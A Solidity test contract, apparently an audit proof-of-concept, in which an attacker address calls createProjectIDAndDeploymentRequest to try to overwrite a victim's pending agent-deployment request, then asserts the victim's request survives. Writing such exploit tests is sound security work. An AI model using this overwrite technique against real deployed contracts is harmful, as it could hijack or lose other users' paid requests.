// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L10_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    string constant PROPOSAL = "eyJ0eXBlIjoiREEifQ==";
    string constant URL1 = "https://solver-a.example";
    string constant URL2 = "https://solver-b.example";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);
        mockToken.mint(VICTIM, 1000);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        vm.prank(VICTIM);
        bytes32 reqId = blueprint.createAgentWithToken(projectId, PROPOSAL, address(0), URL1, address(mockToken));

        // Attacker attempts to overwrite victim's request with same projectId/proposal, different serverURL
        vm.prank(ATTACKER);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)", projectId, PROPOSAL, URL2
            )
        );
        assertTrue(ok, "attacker overwrite failed");

        // Victim's request must still be submittable
        vm.prank(workerAddress);
        bool accepted = blueprint.submitDeploymentRequest(projectId, reqId);
        assertTrue(accepted, "victim request lost");
    }
}
